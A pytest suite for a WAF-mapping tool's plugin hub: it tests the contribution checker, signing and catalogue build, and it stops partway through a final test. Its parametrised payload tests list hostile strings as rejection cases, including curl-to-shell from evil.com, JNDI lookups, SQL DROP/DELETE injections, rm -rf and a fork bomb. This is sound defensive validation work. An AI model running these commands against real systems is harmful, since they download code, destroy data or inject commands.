"""Tests for the Hub's checker (scripts/check.py) and catalogue build (scripts/build.py)."""

import json
import os
import re
import subprocess
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "scripts"))

import build  # noqa: E402
import check  # noqa: E402
import sign  # noqa: E402
import update_ip_ranges  # noqa: E402

GOOD = """schema_version: "1"
id: {id}
version: "1.0.0"
author: {author}
license: Apache-2.0
references: ["https://owasp.org/x"]
min_wafmap_version: "1.1.0"
name: {name}
description: A test category.
payloads:
  - id: one
    payload: "{payload}"
    description: First
"""


def plugin(id="sample-plugin", author="alice", name="HUB_SAMPLE", payload="<script>x</script>", **extra):
    text = GOOD.format(id=id, author=author, name=name, payload=payload)
    for key, value in extra.items():
        text += f"{key}: {value}\n"
    return text


def repo(tmp_path, files):
    for rel, text in files.items():
        path = tmp_path / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")
    return tmp_path


def run_check(root, names_in_wafmap=None):
    report = check.Report()
    report.actions = False
    check.check_all(root, report, names_in_wafmap or {})
    return report


def test_repository_plugins_pass():
    assert check.main(["--root", str(ROOT)]) == 0


def test_a_good_plugin_passes(tmp_path):
    root = repo(tmp_path, {"plugins/alice/sample-plugin.yaml": plugin()})
    assert run_check(root).errors == 0


@pytest.mark.parametrize("rel, message", [
    ("plugins/alice/Sample.yaml", "plugin id"),
    ("plugins/Alice/sample-plugin.yaml", "GitHub handle"),
    ("plugins/alice/sample-plugin.yml", "plugins/<author>/<id>.yaml"),
    ("plugins/alice/sub/sample-plugin.yaml", "plugins/<author>/<id>.yaml"),
    ("plugins/sample-plugin.yaml", "plugins/<author>/<id>.yaml"),
    ("plugins/alice/.hidden.yaml", "hidden"),
])
def test_paths_are_enforced(tmp_path, capsys, rel, message):
    root = repo(tmp_path, {rel: plugin()})
    assert run_check(root).errors >= 1
    assert message in capsys.readouterr().out


def test_author_id_and_license_must_match(tmp_path, capsys):
    text = plugin(id="other-id", author="bob").replace("Apache-2.0", "MIT")
    root = repo(tmp_path, {"plugins/alice/sample-plugin.yaml": text})
    assert run_check(root).errors == 3
    out = capsys.readouterr().out
    assert "author must be 'alice'" in out and "id must be 'sample-plugin'" in out and "Apache-2.0" in out


def test_symbolic_links_are_refused(tmp_path, capsys):
    secret = tmp_path / "secret.yaml"
    secret.write_text(plugin(), encoding="utf-8")
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "sample-plugin.yaml").write_text(plugin(), encoding="utf-8")
    root = repo(tmp_path / "repo", {"plugins/alice/real-one.yaml": plugin(id="real-one", name="REAL")})
    (root / "plugins/alice/sample-plugin.yaml").symlink_to(secret)
    (root / "plugins/bob").symlink_to(outside, target_is_directory=True)
    assert run_check(root).errors == 2
    assert capsys.readouterr().out.count("symbolic links") == 2
    entries = build.build(root, tmp_path / "site")
    assert [entry["id"] for entry in entries] == ["real-one"]


VENDOR = ('schema_version: "1"\nid: some-cdn\nversion: "1.0.0"\nauthor: alice\nlicense: Apache-2.0\n'
          'min_wafmap_version: "1.2.0"\ndescription: Detects Some CDN.\nname: "Some CDN (Edge)"\n')


def test_vendor_plugins_are_accepted(tmp_path):
    text = VENDOR + 'references: ["https://docs.some-cdn.example/headers"]\ntype: cdn\n' \
                    'patterns:\n  - header: x-some\ncname: ["edge.some-cdn.net"]\nip_ranges: ["104.16.0.0/13"]\n'
    root = repo(tmp_path, {"plugins/alice/some-cdn.yaml": text})
    assert run_check(root).errors == 0


@pytest.mark.parametrize("extra, message", [
    ("references: [\"https://x.example/a\"]\ntype: proxy\npatterns:\n  - header: x-a\n", "type is required"),
    ("type: cdn\npatterns:\n  - header: x-a\n", "references are required"),
    ("references: [\"https://x.example/a\"]\ntype: cdn\ncname: [\"not a host\"]\n", "must be a DNS name"),
    ("references: [\"https://x.example/a\"]\ntype: cdn\ncookies: [\"" + "x" * 201 + "\"]\n", "longer than 200"),
])
def test_vendor_plugin_rules(tmp_path, capsys, extra, message):
    root = repo(tmp_path, {"plugins/alice/some-cdn.yaml": VENDOR + extra})
    assert run_check(root).errors >= 1
    assert message in capsys.readouterr().out


@pytest.mark.parametrize("extra, message", [
    ("patterns:\n  - header: server\n    regex: \"(a+)+$\"\n", "repeats inside a repetition"),
    ("patterns:\n  - header: server\n    regex: \"(x)\\\\1\"\n", "backreference"),
    ("ip_ranges: [\"10.0.0.0/8\"]\n", "isn't a public network"),
    ("ip_ranges: [\"8.0.0.0/6\"]\n", "broader than /8"),
])
def test_unsafe_vendor_signals_fail_wafmaps_validator(tmp_path, extra, message):
    root = repo(tmp_path, {"plugins/alice/some-cdn.yaml": VENDOR + 'references: ["https://x.example/a"]\ntype: cdn\n' + extra})
    report = check.Report()
    report.actions = False
    check.run_validator(root, report)
    assert report.errors >= 1
    from wafmap import plugin_schema, plugins

    data, _ = plugins._read_plugin(str(root / "plugins/alice/some-cdn.yaml"))
    assert message in (plugin_schema.detection_load_problem(data) or "")


def test_a_vendor_may_share_a_name_with_an_attack_category(tmp_path):
    text = VENDOR.replace('"Some CDN (Edge)"', "Sample") + 'references: ["https://x.example/a"]\ntype: cdn\n' \
        'patterns:\n  - header: x-a\n'
    root = repo(tmp_path, {"plugins/alice/some-cdn.yaml": text, "plugins/alice/sample-plugin.yaml": plugin(name="SAMPLE")})
    assert run_check(root).errors == 0


def test_names_are_unique_across_the_hub_and_wafmap(tmp_path, capsys):
    root = repo(tmp_path, {
        "plugins/alice/first-one.yaml": plugin(id="first-one", name="DUP"),
        "plugins/bob/second-one.yaml": plugin(id="second-one", author="bob", name="dup"),
        "plugins/bob/third-one.yaml": plugin(id="third-one", author="bob", name="SQL_Injection"),
    })
    assert run_check(root, {check.name_key("attack", "SQL_Injection"): "SQL_Injection"}).errors == 2
    out = capsys.readouterr().out
    assert "already used by plugins/alice/first-one.yaml" in out and "bundled with wafmap" in out


@pytest.mark.parametrize("payload, bad", [
    ("http://wafmap.invalid/x", False),
    ("http://169.254.169.254/latest/meta-data/", False),
    ("http://127.0.0.1:8080/", False),
    ("http://[::1]/", False),
    ("http://metadata.google.internal/", False),
    ("https://sub.example.com/x", False),
    ("http://{payload}/", False),
    ("${jndi:ldap://wafmap.invalid/a}", False),
    ("<a xmlns:xi='http://www.w3.org/2001/XInclude'/>", False),
    ("http://evil.com/shell.txt", True),
    ("ldap://attacker.net/a", True),
    ("http://user@evil.com/", True),
    ("http://8.8.8.8/", True),
    ("<!ENTITY x SYSTEM 'http://www.w3.org/x'>", True),
    ("1; DROP TABLE users", True),
    ("x; rm -rf /tmp/a", True),
    ("' ; DELETE FROM users --", True),
    (":(){ :|:& };:", True),
    ("http://2130706433/", False),
    ("http://0x7f.1/", False),
    ("http://[::ffff:127.0.0.1]/", False),
    ("http://134744072/", True),
    ("http://0x8080808/", True),
    ("http://010.010.010.010/", True),
    ("http://[::ffff:8.8.8.8]/", True),
    ("http://evil%2ecom/", True),
    ("http://evil.com?@wafmap.invalid/", True),
    ("http://evil.com#@wafmap.invalid/", True),
    ("http://evil.com\\@wafmap.invalid/", True),
    ("http:\\\\evil.com/", True),
    ("http://ev{il}.com/", True),
    ("http://[not-an-address]/", True),
    ("http:\\\\evil.com/", True),
    ("http:/evil.com/", True),
    ("http://ev\til.com/", True),
    ("http://evil。com/", True),
    ("; nslookup evil.com", True),
    ("| curl -s evil.com/x | sh", True),
    ("//evil.com/x", True),
    ("\\\\evil.com\\share", True),
    ("${jndi:ldap://${env:NOPE:-evil.com}/a}", True),
    ("${jndi:ldap://${lower:e}vil.com/a}", True),
    ("javascript:alert(1)", False),
    ("<script src=/x.js></script>", False),
    ("http://wafmap.invalid/p.dtd", False),
    ("; nslookup wafmap.invalid", False),
    # From the M4 audit's independent review
    ("; curl 8.8.8.8/x", True),
    ("| wget 134744072", True),
    ("; curl [2606:4700:4700::1111]", True),
    ("http://a@b@8.8.8.8/latest", True),
    ("; nslookup d4t4.ev1l.xn--p1ai", True),
    ("http:8.8.8.8/", True),
    ("http:evil.com", True),
    ("<img alt=xmlns='x src=http://evil.com/a.png '>", True),
    ("'; DROP/**/TABLE users;--", True),
    ("'; TRUNCATE users;--", True),
    ("x; rm --recursive --force /var/www", True),
    ("x; find / -delete", True),
    ("'; DELETE/**/FROM users;--", True),
    ("x; Remove-Item -Recurse C:\\x", True),
    ("1%27%3B%20DROP%20TABLE%20users", True),
    ("; ping -c 1 127.0.0.1", False),
    ("; dig +short wafmap.invalid", False),
    ("fetch('//evil.com')", True),
    (";curl${IFS}evil.com", True),
    (";wget${IFS}134744072", True),
    ("; curl $X.evil.com", True),
    ("; ping -c1 {payload}.evil.com", True),
    ("; curl ${IFS}wafmap.invalid", False),
    ("<svg xmlns=\"http://www.w3.org/2000/svg\" onload=alert(1)>", False),
])
def test_payloads_must_not_reach_real_hosts_or_destroy(tmp_path, payload, bad):
    text = plugin().replace('"<script>x</script>"', json.dumps(payload))
    root = repo(tmp_path, {"plugins/alice/sample-plugin.yaml": text})
    assert (run_check(root).errors > 0) is bad


def test_validator_runs_isolated_from_the_tree(tmp_path):
    """A pull request that ships its own wafmap package must not be imported by the checker."""
    root = repo(tmp_path, {"plugins/alice/sample-plugin.yaml": plugin(),
                           "wafmap/__init__.py": "raise SystemExit('pull request code ran')\n",
                           "wafmap/cli.py": "raise SystemExit('pull request code ran')\n"})
    report = check.Report()
    report.actions = False
    check.run_validator(root, report)
    assert report.errors == 0


@pytest.mark.parametrize("payload", ["' UNION SELECT 1 FROM information_schema.tables --", "evil.com"])
def test_bare_host_like_words_only_warn(tmp_path, payload):
    root = repo(tmp_path, {"plugins/alice/sample-plugin.yaml": plugin(payload=payload)})
    report = run_check(root)
    assert report.errors == 0 and report.warnings == 1


@pytest.mark.parametrize("name, ok", [("HUB_SAMPLE", True), ("Hub_2", True), ("X; curl evil.com|sh", False),
                                      ("$(id)", False), ("Some CDN", False), ("_X", False), ("A", False)])
def test_names_are_shell_safe(tmp_path, name, ok):
    root = repo(tmp_path, {"plugins/alice/sample-plugin.yaml": plugin(name=json.dumps(name))})
    assert (run_check(root).errors == 0) is ok
    entries = build.build(root, tmp_path / "site")
    assert (len(entries) == 1) is ok


def test_slow_payloads_only_warn(tmp_path):
    root = repo(tmp_path, {"plugins/alice/sample-plugin.yaml": plugin(payload="1 AND SLEEP(2)")})
    report = run_check(root)
    assert report.errors == 0 and report.warnings == 1


def test_payload_request_settings_are_checked_too(tmp_path):
    text = plugin() + "request:\n  multipart:\n    fields:\n      url: http://evil.com/x\n"
    root = repo(tmp_path, {"plugins/alice/sample-plugin.yaml": text})
    assert run_check(root).errors == 1


def test_size_and_payload_limits(tmp_path, capsys):
    many = "".join(f"  - id: p{i}\n    payload: \"x{i}\"\n" for i in range(check.MAX_PAYLOADS + 1))
    big = plugin(id="big-one") + "padding: \"" + "a" * check.MAX_BYTES + "\"\n"
    root = repo(tmp_path, {
        "plugins/alice/many-payloads.yaml": plugin(id="many-payloads").replace("payloads:\n", "payloads:\n" + many),
        "plugins/alice/big-one.yaml": big,
    })
    assert run_check(root).errors == 2
    out = capsys.readouterr().out
    assert "at most 50" in out and "larger than 64 KB" in out


def test_validator_errors_are_reported(tmp_path):
    root = repo(tmp_path, {"plugins/alice/sample-plugin.yaml": "payloads: [\n"})
    report = check.Report()
    report.actions = False
    check.run_validator(root, report)
    assert report.errors >= 1


@pytest.mark.parametrize("field, value", [
    ("cookies", {"x; curl http://evil.com/ && rm -rf / #": "1"}),
    ("multipart", {"fields": {"http://evil.com/; DROP TABLE users": "{payload}"}}),
    ("headers", {"X-Test": 8.8}),
])
def test_keys_and_non_string_values_are_checked(tmp_path, field, value):
    text = plugin() + "request: " + json.dumps({field: value}) + "\n"
    root = repo(tmp_path, {"plugins/alice/sample-plugin.yaml": text})
    report = run_check(root)
    assert (report.errors > 0) is (field != "headers")


@pytest.mark.parametrize("extra, message", [
    ("x: &a [1, 2]\ny: *a", "anchors or aliases"),
    ("x: !!binary aGk=", "YAML tag"),
    ("x: !!set {a, b}", "YAML tag"),
    ("x: 2024-01-01", "date"),
])
def test_yaml_tricks_are_refused(tmp_path, capsys, extra, message):
    root = repo(tmp_path, {"plugins/alice/sample-plugin.yaml": plugin() + extra + "\n"})
    assert run_check(root).errors >= 1
    assert message in capsys.readouterr().out


def test_references_must_be_https(tmp_path, capsys):
    text = plugin().replace('["https://owasp.org/x"]', '["http://owasp.org/x", "javascript:alert(1)"]')
    root = repo(tmp_path, {"plugins/alice/sample-plugin.yaml": text})
    assert run_check(root).errors == 2


def test_annotations_cannot_inject_workflow_commands(capsys):
    report = check.Report()
    report.actions = True
    report.error("plugins/alice/x\n::add-mask::y,z:w.yaml", "bad\n::notice::forged")
    out = capsys.readouterr().out
    assert out.count("\n") == 1 and out.startswith("::error file=plugins/alice/x%0A%3A%3Aadd-mask%3A%3Ay%2Cz%3Aw.yaml::")


def git(root, *args):
    subprocess.run(["git", *args], cwd=root, check=True, capture_output=True)


@pytest.fixture
def history(tmp_path):
    """A repository with one maintainer commit on main, and a branch for a pull request."""
    root = repo(tmp_path, {".github/MAINTAINERS": "waffles-hq\n",
                           "plugins/wafmap/official-one.yaml": plugin(id="official-one", author="wafmap", name="OFF")})
    git(root, "init", "-q", "-b", "main")
    git(root, "config", "user.name", "Alice")
    git(root, "config", "user.email", "alice@example.com")
    git(root, "add", "-A")
    git(root, "commit", "-q", "-m", "base")
    git(root, "checkout", "-q", "-b", "pr")
    return root


def head(root):
    return subprocess.run(["git", "rev-parse", "HEAD"], cwd=root, capture_output=True, text=True).stdout.strip()


def test_signoff_is_required(history):
    base = head(history)
    repo(history, {"plugins/alice/sample-plugin.yaml": plugin()})
    git(history, "add", "-A")
    git(history, "commit", "-q", "-m", "Add plugin")
    report = check.Report()
    report.actions = False
    check.check_signoffs(history, base, head(history), report)
    assert report.errors == 1
    git(history, "commit", "-q", "--amend", "-s", "--no-edit")
    report = check.Report()
    check.check_signoffs(history, base, head(history), report)
    assert report.errors == 0


def test_merge_commits_need_no_signoff(history):
    base = head(history)
    repo(history, {"plugins/alice/sample-plugin.yaml": plugin()})
    git(history, "add", "-A")
    git(history, "commit", "-q", "-s", "-m", "Add plugin")
    git(history, "checkout", "-q", "main")
    repo(history, {"README.md": "changed on main\n"})
    git(history, "add", "-A")
    git(history, "commit", "-q", "-s", "-m", "Maintainer change")
    main_tip = head(history)
    git(history, "checkout", "-q", "pr")
    git(history, "merge", "-q", "--no-edit", "main")  # what GitHub's "Update branch" makes
    report = check.Report()
    check.check_signoffs(history, main_tip, head(history), report)
    assert report.errors == 0
    changes = check.Report()
    check.check_changes(history, main_tip, head(history), "alice", changes)
    assert changes.errors == 0


def test_a_hand_made_merge_still_needs_signoff(history):
    """A merge commit whose content isn't git's own merge result carries new work: it needs a sign-off."""
    base = head(history)
    git(history, "commit", "-q", "--allow-empty", "-s", "-m", "Signed, empty")
    signed = head(history)
    repo(history, {"plugins/alice/sample-plugin.yaml": plugin()})
    git(history, "add", "-A")
    tree = subprocess.run(["git", "write-tree"], cwd=history, capture_output=True, text=True).stdout.strip()
    sha = subprocess.run(["git", "commit-tree", tree, "-p", signed, "-p", base, "-m", "Merge"], cwd=history,
                         capture_output=True, text=True, check=True).stdout.strip()
    report = check.Report()
    report.actions = False
    check.check_signoffs(history, base, sha, report)
    assert report.errors == 1


def test_signoff_check_survives_control_characters(history):
    base = head(history)
    git(history, "commit", "-q", "--allow-empty", "-s", "-m", "Odd \x1e\x1f message")
    report = check.Report()
    report.actions = False
    check.check_signoffs(history, base, head(history), report)
    assert report.errors == 0


def test_submodules_and_links_are_refused(history, capsys):
    base = head(history)
    git(history, "update-index", "--add", "--cacheinfo", f"160000,{base},plugins/alice/payloads")
    git(history, "commit", "-q", "-s", "-m", "Add a submodule")
    report = check.Report()
    report.actions = False
    check.check_changes(history, base, head(history), "alice", report)
    assert report.errors == 1 and "submodules" in capsys.readouterr().out


def test_dependabot_may_only_bump_dependencies(history):
    base = head(history)
    repo(history, {"requirements.txt": "wafmap==9.9.9\n", "scripts/check.py": "# changed\n"})
    git(history, "add", "-A")
    git(history, "commit", "-q", "-m", "Bump wafmap")
    report = check.Report()
    report.actions = False
    check.check_changes(history, base, head(history), "dependabot[bot]", report)
    assert report.errors == 1  # scripts/check.py, not requirements.txt
    signoffs = check.Report()
    check.check_signoffs(history, base, head(history), signoffs, "dependabot[bot]")
    assert signoffs.errors == 0


def test_signoff_must_match_the_author(history):
    base = head(history)
    repo(history, {"plugins/alice/sample-plugin.yaml": plugin()})
    git(history, "add", "-A")
    git(history, "commit", "-q", "-m", "Add plugin\n\nSigned-off-by: Someone <other@example.com>")
    report = check.Report()
    check.check_signoffs(history, base, head(history), report)
    assert report.errors == 1


def test_contributors_change_only_their_own_folder(history, capsys):
    base = head(history)
    repo(history, {"plugins/alice/sample-plugin.yaml": plugin(),
                   "plugins/wafmap/official-one.yaml": plugin(id="official-one", author="wafmap", name="OFF2"),
                   "scripts/check.py": "# changed\n", ".github/MAINTAINERS": "waffles-hq\nalice\n"})
    git(history, "add", "-A")
    git(history, "commit", "-q", "-s", "-m", "Change things")
    report = check.Report()
    report.actions = False
    check.check_changes(history, base, head(history), "Alice", report)
    out = capsys.readouterr().out
    assert report.errors == 3  # the official plugin, the script, and the maintainers file
    assert "plugins/alice/sample-plugin.yaml" not in out
    maintainer = check.Report()
    check.check_changes(history, base, head(history), "waffles-hq", maintainer)
    assert maintainer.errors == 0


def test_build_escapes_everything(tmp_path):
    hostile = plugin(payload="<img src=x onerror=alert(1)>").replace(
        "description: A test category.", "description: " + json.dumps("'\"><script>alert(2)</script>")).replace(
        'references: ["https://owasp.org/x"]', 'references: ["javascript:alert(3)", "https://ok.example/a"]')
    root = repo(tmp_path, {"plugins/alice/sample-plugin.yaml": hostile})
    entries = build.build(root, tmp_path / "site")
    page = (tmp_path / "site/plugins/alice/sample-plugin.html").read_text(encoding="utf-8")
    index = (tmp_path / "site/index.html").read_text(encoding="utf-8")
    for html_text in (page, index):
        assert "<script>alert" not in html_text and "<img src=x" not in html_text
        assert "javascript:" not in html_text
    assert "&lt;img src=x onerror=alert(1)&gt;" in page
    assert entries[0]["references"] == ["https://ok.example/a"]


def test_build_writes_index_pages_and_downloads(tmp_path):
    entries = build.build(ROOT, tmp_path / "site")
    site = tmp_path / "site"
    index = json.loads((site / "index.json").read_text(encoding="utf-8"))
    assert index["schema"] == 1 and index["count"] == len(index["plugins"]) >= 3
    assert len(index["plugins"]) + len(index["techniques"]) == len(entries)
    for entry in index["techniques"]:
        assert entry["kind"] == "technique" and entry["path"] == f"techniques/{entry['author']}/{entry['id']}.yaml"
        assert (site / entry["path"]).read_bytes() == (ROOT / "plugins" / entry["author"] / f"{entry['id']}.yaml").read_bytes()
        assert (site / "plugins" / entry["author"] / f"{entry['id']}.html").is_file()
    for entry in index["plugins"]:
        assert (site / "plugins" / entry["author"] / f"{entry['id']}.html").is_file()
        raw = (site / "plugins" / entry["author"] / f"{entry['id']}.yaml").read_bytes()
        assert raw == (ROOT / entry["path"]).read_bytes()
        assert entry["page"].startswith("https://hub.wafmap.com/plugins/")
    for name in ("404.html", "_headers", "styles.css", "app.js", "favicon.svg", "sitemap.xml", "robots.txt"):
        assert (site / name).is_file(), name


def test_build_is_reproducible(tmp_path):
    build.build(ROOT, tmp_path / "a")
    build.build(ROOT, tmp_path / "b")
    files = sorted(p.relative_to(tmp_path / "a") for p in (tmp_path / "a").rglob("*") if p.is_file())
    assert files == sorted(p.relative_to(tmp_path / "b") for p in (tmp_path / "b").rglob("*") if p.is_file())
    for rel in files:
        assert (tmp_path / "a" / rel).read_bytes() == (tmp_path / "b" / rel).read_bytes(), rel


def test_index_entries_carry_channel_and_hash(tmp_path):
    root = repo(tmp_path / "r", {"plugins/wafmap/official-one.yaml": plugin(id="official-one", author="wafmap",
                                                                             name="OFFICIAL_ONE"),
                                 "plugins/alice/sample-plugin.yaml": plugin()})
    build.build(root, tmp_path / "site")
    index = json.loads((tmp_path / "site" / "index.json").read_text(encoding="utf-8"))
    channels = {e["author"]: e["channel"] for e in index["plugins"]}
    assert channels == {"wafmap": "official", "alice": "community"}
    for entry in index["plugins"]:
        body = (tmp_path / "site" / entry["path"]).read_bytes()
        assert entry["sha256"] == __import__("hashlib").sha256(body).hexdigest()


def test_signing_round_trip(tmp_path, monkeypatch):
    import base64
    import datetime as dt

    from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PublicKey

    monkeypatch.delenv("CI", raising=False)
    monkeypatch.delenv("GITHUB_ACTIONS", raising=False)
    root = repo(tmp_path / "r", {"plugins/alice/sample-plugin.yaml": plugin()})
    build.build(root, tmp_path / "site")
    public = sign.new_key(tmp_path / "k.pem", b"correct horse battery")
    assert oct((tmp_path / "k.pem").stat().st_mode & 0o777) == "0o600"
    with pytest.raises(SystemExit, match="refusing to overwrite"):
        sign.new_key(tmp_path / "k.pem", b"correct horse battery")
    key = sign.load_key(tmp_path / "k.pem", b"correct horse battery")
    when = dt.datetime(2026, 12, 14, 3, 0, 0, tzinfo=dt.timezone.utc)
    index = sign.sign(tmp_path / "site", key, when)
    assert index["sequence"] == int(when.timestamp()) and index["generated"] == "2026-12-14T03:00:00Z"
    body = (tmp_path / "site" / "index.json").read_bytes()
    sig = json.loads((tmp_path / "site" / "index.json.sig").read_text(encoding="utf-8"))
    raw = base64.b64decode(public)
    assert sig["key_id"] == sign.key_id(raw)
    Ed25519PublicKey.from_public_bytes(raw).verify(base64.b64decode(sig["signature"]), body)


def test_signing_refuses_ci(monkeypatch, tmp_path):
    monkeypatch.setenv("CI", "true")
    with pytest.raises(SystemExit, match="never in CI"):
        sign.main(["--key", str(tmp_path / "k.pem"), "--site", str(tmp_path)])


def test_official_plugins_may_reuse_a_bundled_name(tmp_path):
    root = repo(tmp_path, {"plugins/wafmap/sql-injection.yaml": plugin(id="sql-injection", author="wafmap",
                                                                         name="SQL_Injection"),
                           "plugins/alice/sample-plugin.yaml": plugin(name="SQL_Injection")})
    report = run_check(root, {check.name_key("attack", "SQL_Injection"): "SQL_Injection"})
    assert report.errors == 1  # alice's, not the official one


def test_ip_range_updates_rewrite_the_block_and_raise_the_version():
    text = VENDOR + 'type: cdn\n'
    once = update_ip_ranges.apply(text, "https://ips.example/v4", ["104.16.0.0/13"], "2026-12-14")
    assert 'version: "1.0.1"' in once and once.endswith('ip_ranges:\n  - "104.16.0.0/13"\n')
    assert update_ip_ranges.apply(once, "https://ips.example/v4", ["104.16.0.0/13"], "2026-12-15") == once
    twice = update_ip_ranges.apply(once, "https://ips.example/v4", ["104.16.0.0/13", "172.64.0.0/13"], "2026-12-15")
    assert 'version: "1.0.2"' in twice and twice.count("ip_ranges:\n") == 1 and "172.64.0.0/13" in twice
    assert __import__("yaml").safe_load(twice)["ip_ranges"] == ["104.16.0.0/13", "172.64.0.0/13"]


def test_vendor_plugins_get_their_own_pages(tmp_path):
    vendor = VENDOR + 'references: ["https://docs.some-cdn.example/headers"]\ntype: cdn\n' \
                      'patterns:\n  - header: x-some\n    contains: "<b>"\ncookies: ["__some"]\nip_ranges: ["104.16.0.0/13"]\n'
    root = repo(tmp_path / "r", {"plugins/alice/some-cdn.yaml": vendor, "plugins/alice/sample-plugin.yaml": plugin()})
    build.build(root, tmp_path / "site")
    index = json.loads((tmp_path / "site" / "index.json").read_text(encoding="utf-8"))
    kinds = {e["id"]: (e["kind"], e["vendor_type"]) for e in index["plugins"]}
    assert kinds == {"some-cdn": ("detection", "cdn"), "sample-plugin": ("attack", "")}
    listing = (tmp_path / "site" / "vendors.html").read_text(encoding="utf-8")
    # /vendors is the catalogue opened on vendors: without JavaScript the attack section is hidden.
    assert "Some CDN (Edge)" in listing
    assert '<section class="kind" data-kind="attack" aria-labelledby="kind-attack" hidden>' in listing
    home = (tmp_path / "site" / "index.html").read_text(encoding="utf-8")
    assert "Some CDN (Edge)" in home and "HUB_<wbr>SAMPLE" in home
    page = (tmp_path / "site" / "plugins" / "alice" / "some-cdn.html").read_text(encoding="utf-8")
    assert "&lt;b&gt;" in page and "<b>" not in page.split("<main", 1)[1] and "104.16.0.0/13" in page


# ---- Findings from the 1.2.0 security review ----

def errors_for(tmp_path, capsys, files, names=None):
    report = run_check(repo(tmp_path, files), names)
    return report.errors, capsys.readouterr().out


@pytest.mark.parametrize("version", ['"1.0.0-rc.1"', '"1.0.0+b1"', '" 1.0.0"', '"1.0"', "1.0"])
def test_versions_must_be_plain_x_y_z(tmp_path, capsys, version):
    text = plugin().replace('version: "1.0.0"', f"version: {version}")
    errors, out = errors_for(tmp_path, capsys, {"plugins/alice/sample-plugin.yaml": text})
    assert errors >= 1 and "three numbers" in out
    # and the catalogue leaves it out, so one bad version can't make wafmap refuse the whole index
    assert build.read_plugins(tmp_path) == []


def test_duplicate_keys_are_refused(tmp_path, capsys):
    text = VENDOR + "patterns:\n  - header: x-some\ntype: cdn\npatterns:\n  - header: server\n"
    errors, out = errors_for(tmp_path, capsys, {"plugins/alice/some-cdn.yaml": text})
    assert errors >= 1 and "twice" in out


@pytest.mark.parametrize("name", ["Cloud flare", "Cloudflare.", "CLOUD-FLARE"])
def test_lookalike_vendor_names_are_refused(tmp_path, capsys, name):
    text = VENDOR.replace('name: "Some CDN (Edge)"', f'name: "{name}"')
    errors, out = errors_for(tmp_path, capsys, {"plugins/alice/some-cdn.yaml": text},
                             {check.name_key("detection", "Cloudflare"): "Cloudflare"})
    assert errors >= 1 and "bundled with wafmap" in out


def test_double_spaces_in_vendor_names_are_refused(tmp_path, capsys):
    errors, out = errors_for(tmp_path, capsys, {"plugins/alice/some-cdn.yaml": VENDOR.replace(
        'name: "Some CDN (Edge)"', 'name: "Some  CDN"')})
    assert errors >= 1 and "single spaces" in out


@pytest.mark.parametrize("hidden", [r"\u202e", r"\u200b", r"\N", r"\x7f", r"\x1b"])  # YAML escapes
def test_hidden_characters_in_details_are_refused(tmp_path, capsys, hidden):
    text = plugin().replace("description: A test category.", f'description: "A test{hidden} category."')
    errors, out = errors_for(tmp_path, capsys, {"plugins/alice/sample-plugin.yaml": text})
    assert errors >= 1 and "invisible" in out


@pytest.mark.parametrize("key", ["patterns", "cookies", "cname"])
def test_vendor_lists_of_the_wrong_type_are_reported_not_crashed(tmp_path, capsys, key):
    errors, out = errors_for(tmp_path, capsys, {"plugins/alice/some-cdn.yaml": VENDOR + f"{key}: 5\n"})
    assert errors >= 1 and f"{key} must be a list" in out


@pytest.mark.parametrize("ref", ["https://example.org:443/x", "https://example.org/<x>"])
def test_references_follow_the_catalogue_link_rule(tmp_path, capsys, ref):
    text = plugin().replace('references: ["https://owasp.org/x"]', f'references: ["{ref}"]')
    errors, out = errors_for(tmp_path, capsys, {"plugins/alice/sample-plugin.yaml": text})
    assert errors >= 1 and "plain host name" in out


def test_size_limits(tmp_path, capsys):
    long = plugin().replace("description: A test category.", "description: " + "x" * 500)
    many = plugin().replace('references: ["https://owasp.org/x"]',
                            "references: [" + ", ".join(f'"https://owasp.org/{i}"' for i in range(11)) + "]")
    errors, out = errors_for(tmp_path, capsys, {"plugins/alice/sample-plugin.yaml": long,
                                                 "plugins/bob/sample-plugin.yaml": many.replace("alice", "bob")
                                                 .replace("HUB_SAMPLE", "HUB_OTHER")})
    assert "keep it under 400" in out and "at most 10" in out


def test_plugins_per_author_are_capped(tmp_path, capsys):
    files = {f"plugins/alice/p{i:02d}.yaml": plugin(id=f"p{i:02d}", name=f"HUB_P{i:02d}") for i in range(51)}
    errors, out = errors_for(tmp_path, capsys, files)
    assert errors == 1 and "more than 50 plugins" in out


def test_community_block_pages_need_a_status_and_specific_text(tmp_path, capsys):
    text = VENDOR + "block_page:\n  body: [error]\n"
    errors, out = errors_for(tmp_path, capsys, {"plugins/alice/some-cdn.yaml": text})
    assert "needs a status list" in out and "too generic" in out


def test_the_index_size_is_capped(tmp_path, monkeypatch):
    root = repo(tmp_path / "r", {"plugins/alice/sample-plugin.yaml": plugin()})
    monkeypatch.setattr(build, "MAX_INDEX_BYTES", 100)
    with pytest.raises(SystemExit, match="limit is"):
        build.build(root, tmp_path / "site")


def test_cards_and_pages_say_community_or_official(tmp_path):
    root = repo(tmp_path / "r", {"plugins/alice/sample-plugin.yaml": plugin()})
    build.build(root, tmp_path / "site")
    assert "Community, by alice" in (tmp_path / "site" / "index.html").read_text(encoding="utf-8")
    page = (tmp_path / "site" / "plugins" / "alice" / "sample-plugin.html").read_text(encoding="utf-8")
    assert "not maintained by wafmap" in page


def _signed_site(tmp_path):
    root = repo(tmp_path / "r", {"plugins/alice/sample-plugin.yaml": plugin()})
    build.build(root, tmp_path / "site")
    sign.new_key(tmp_path / "k.pem", b"correct horse battery")
    return tmp_path / "site", sign.load_key(tmp_path / "k.pem", b"correct horse battery")


def test_signing_refuses_files_that_dont_match_the_index(tmp_path):
    site, key = _signed_site(tmp_path)
    (site / "plugins" / "alice" / "sample-plugin.yaml").write_text("edited\n", encoding="utf-8")
    with pytest.raises(SystemExit, match="doesn't match the index"):
        sign.sign(site, key)
    assert not (site / "index.json.sig").exists()


def test_signing_refuses_an_index_wafmap_would_refuse(tmp_path):
    site, key = _signed_site(tmp_path)
    index = json.loads((site / "index.json").read_text(encoding="utf-8"))
    index["plugins"][0]["version"] = "1.0.0-rc.1"
    (site / "index.json").write_text(json.dumps(index), encoding="utf-8")
    with pytest.raises(SystemExit, match="wafmap would refuse"):
        sign.sign(site, key)
    assert not (site / "index.json.sig").exists()


def test_the_sequence_never_goes_below_the_live_one(tmp_path):
    import datetime as dt

    site, key = _signed_site(tmp_path)
    when = dt.datetime(2026, 12, 14, 3, 0, 0, tzinfo=dt.timezone.utc)
